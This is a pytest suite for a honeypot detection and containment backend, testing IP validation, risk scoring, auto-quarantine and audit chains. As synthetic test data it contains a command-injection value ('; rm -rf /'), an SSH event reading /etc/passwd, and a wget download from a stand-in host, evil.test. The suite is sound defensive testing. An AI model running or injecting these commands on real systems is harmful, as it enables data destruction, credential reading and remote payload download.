"""Tests for containment validation, correlation engine, and FastAPI endpoints."""

from __future__ import annotations

import sys
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend.containment import (
    get_active_rules,
    quarantine_ip,
    reset_dry_run_rules,
    validate_target_ip,
)
from backend.db import init_db, verify_audit_chain
from backend.main import app


@pytest.fixture()
def api_client(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> TestClient:
    """Provide a FastAPI TestClient wired to an isolated DB and dry-run nftables."""
    db_file = tmp_path / "test_engine.db"
    monkeypatch.setenv("HMG_DB_PATH", str(db_file))
    monkeypatch.setenv("HMG_NFT_DRY_RUN", "1")
    reset_dry_run_rules()
    init_db()
    with TestClient(app) as client:
        yield client
    reset_dry_run_rules()


def test_containment_rejects_protected_and_out_of_subnet_ips(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("HMG_NFT_DRY_RUN", "1")
    reset_dry_run_rules()

    for bad_ip in (
        "10.10.20.50",
        "10.10.10.1",
        "10.10.20.1",
        "8.8.8.8",
        "10.10.10.10; rm -rf /",
    ):
        with pytest.raises(ValueError):
            validate_target_ip(bad_ip)
        with pytest.raises(ValueError):
            quarantine_ip(bad_ip, reason="invalid test")

    assert validate_target_ip("10.10.10.10") == "10.10.10.10"
    first = quarantine_ip("10.10.10.10", reason="test")
    second = quarantine_ip("10.10.10.10", reason="test")
    assert first["action"] == "quarantined"
    assert second["action"] == "already_quarantined"
    assert len(get_active_rules()) == 1


def test_medium_risk_creates_pending_approval_without_auto_block(
    api_client: TestClient,
) -> None:
    # SMB probe (+30) + HTTP /admin probe (+25) = 55 (Medium: 40-69)
    smb_resp = api_client.post(
        "/api/events",
        json={
            "source_ip": "10.10.10.10",
            "source_port": 44100,
            "target_ip": "10.10.10.1",
            "target_port": 4450,
            "honeypot_service": "smb_decoy",
            "event_type": "smb_probe",
            "details": {"shares": ["Billing", "IPC$"]},
            "timestamp": "2026-12-18T11:30:00Z",
        },
    )
    assert smb_resp.status_code == 201
    assert smb_resp.json()["risk_score"] == 30
    assert smb_resp.json()["incident"] is None

    http_resp = api_client.post(
        "/api/events",
        json={
            "source_ip": "10.10.10.10",
            "source_port": 44101,
            "target_ip": "10.10.10.1",
            "target_port": 8088,
            "honeypot_service": "http_decoy",
            "event_type": "http_sensitive_probe",
            "details": {
                "method": "GET",
                "path": "/admin",
                "user_agent": "curl/8.5.0",
            },
            "timestamp": "2026-12-18T11:31:00Z",
        },
    )
    assert http_resp.status_code == 201
    body = http_resp.json()
    assert body["risk_score"] == 55
    assert body["incident"]["status"] == "pending_approval"
    assert body["quarantine"] is None
    assert get_active_rules() == []


def test_high_risk_sequence_auto_quarantines_and_records_audit(
    api_client: TestClient,
) -> None:
    # SSH login (+35) + SSH post-login cat /etc/passwd (+45) = 80 (>= 70)
    login_resp = api_client.post(
        "/api/events",
        json={
            "source_ip": "10.10.10.10",
            "source_port": 51001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_login_attempt",
            "details": {"username": "root", "password": "synthetic-password", "session_id": "sess-1"},
            "timestamp": "2026-12-18T11:32:00Z",
        },
    )
    assert login_resp.status_code == 201
    assert login_resp.json()["risk_score"] == 35

    cmd_resp = api_client.post(
        "/api/events",
        json={
            "source_ip": "10.10.10.10",
            "source_port": 51001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_command",
            "details": {
                "username": "root",
                "command": "cat /etc/passwd",
                "session_id": "sess-1",
            },
            "timestamp": "2026-12-18T11:32:20Z",
        },
    )
    assert cmd_resp.status_code == 201
    body = cmd_resp.json()
    assert body["risk_score"] == 80
    assert body["incident"]["status"] == "auto_quarantined"
    assert body["quarantine"]["action"] == "quarantined"

    incident_id = body["incident"]["id"]
    detail = api_client.get(f"/api/incidents/{incident_id}").json()
    assert detail["status"] == "auto_quarantined"
    assert "cat /etc/passwd" in detail["iocs"]["commands"]
    assert "root" in detail["iocs"]["usernames"]
    assert any("T1110" in tag["id"] for tag in detail["mitre_tags"])
    assert any("T1059" in tag["id"] for tag in detail["mitre_tags"])
    assert len(detail["timeline"]) == 2
    assert "automatically blocked" in detail["owner_summary"]

    rules = api_client.get("/api/firewall/rules").json()
    assert rules["count"] == 1
    assert rules["rules"][0]["ip"] == "10.10.10.10"

    audit_verify = api_client.get("/api/audit/verify").json()
    assert audit_verify["valid"] is True
    assert audit_verify["checked_records"] >= 3


def test_manual_release_updates_status_and_keeps_audit_valid(
    api_client: TestClient,
) -> None:
    api_client.post(
        "/api/events",
        json={
            "source_ip": "10.10.10.10",
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_login_attempt",
            "details": {"username": "admin", "session_id": "sess-2"},
            "timestamp": "2026-12-18T11:35:00Z",
        },
    )
    api_client.post(
        "/api/events",
        json={
            "source_ip": "10.10.10.10",
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_command",
            "details": {
                "username": "admin",
                "command": "wget http://evil.test/payload.sh",
                "session_id": "sess-2",
            },
            "timestamp": "2026-12-18T11:35:10Z",
        },
    )

    assert len(get_active_rules()) == 1

    release_resp = api_client.post("/api/release/10.10.10.10")
    assert release_resp.status_code == 200
    release_body = release_resp.json()
    assert release_body["release"]["action"] == "released"
    assert release_body["incidents"][0]["status"] == "released"
    assert get_active_rules() == []

    incidents = api_client.get("/api/incidents").json()
    assert incidents[0]["status"] == "released"

    verify_res = verify_audit_chain()
    assert verify_res["valid"] is True
    assert verify_res["broken_at_id"] is None


def test_settings_toggle_manual_quarantine_dismiss_and_ws(
    api_client: TestClient,
) -> None:
    health = api_client.get("/api/health").json()
    assert health["status"] == "ok"
    assert health["audit_valid"] is True

    # Disable auto-block so high-risk events remain pending_approval
    toggle_resp = api_client.post("/api/settings/auto-block")
    assert toggle_resp.status_code == 200
    assert toggle_resp.json()["auto_block_enabled"] is False
    assert api_client.get("/api/settings").json()["auto_block_enabled"] is False

    with api_client.websocket_connect("/ws") as ws:
        api_client.post(
            "/api/events",
            json={
                "source_ip": "10.10.10.20",
                "target_ip": "10.10.10.1",
                "target_port": 2222,
                "honeypot_service": "ssh_decoy",
                "event_type": "ssh_login_attempt",
                "details": {"username": "nurse", "session_id": "s-20"},
                "timestamp": "2026-12-18T11:36:00Z",
            },
        )
        ws_msg = ws.receive_json()
        assert ws_msg["type"] == "event_received"

        resp = api_client.post(
            "/api/events",
            json={
                "source_ip": "10.10.10.20",
                "target_ip": "10.10.10.1",
                "target_port": 2222,
                "honeypot_service": "ssh_decoy",
                "event_type": "ssh_command",
                "details": {"username": "nurse", "command": "uname -a", "session_id": "s-20"},
                "timestamp": "2026-12-18T11:36:10Z",
            },
        )
        assert resp.json()["risk_score"] == 80
        assert resp.json()["incident"]["status"] == "pending_approval"
        assert get_active_rules() == []

    # Manual quarantine then dismiss on another incident
    q_resp = api_client.post("/api/quarantine/10.10.10.20")
    assert q_resp.status_code == 200
    assert q_resp.json()["incident"]["status"] == "quarantined"
    assert len(get_active_rules()) == 1

    # Protected IP rejected by API
    bad_q = api_client.post("/api/quarantine/10.10.20.50")
    assert bad_q.status_code == 400

    inc_id = q_resp.json()["incident"]["id"]
    dismiss_resp = api_client.post(f"/api/incidents/{inc_id}/dismiss")
    assert dismiss_resp.status_code == 200
    assert dismiss_resp.json()["status"] == "dismissed"

    devices = api_client.get("/api/devices").json()
    assert devices[0]["ip_address"] == "10.10.10.20"
    assert devices[0]["event_count"] == 2

    events = api_client.get("/api/events?source_ip=10.10.10.20").json()
    assert len(events) == 2

    audit_entries = api_client.get("/api/audit").json()
    assert len(audit_entries) >= 4
    assert api_client.get("/api/audit/verify").json()["valid"] is True

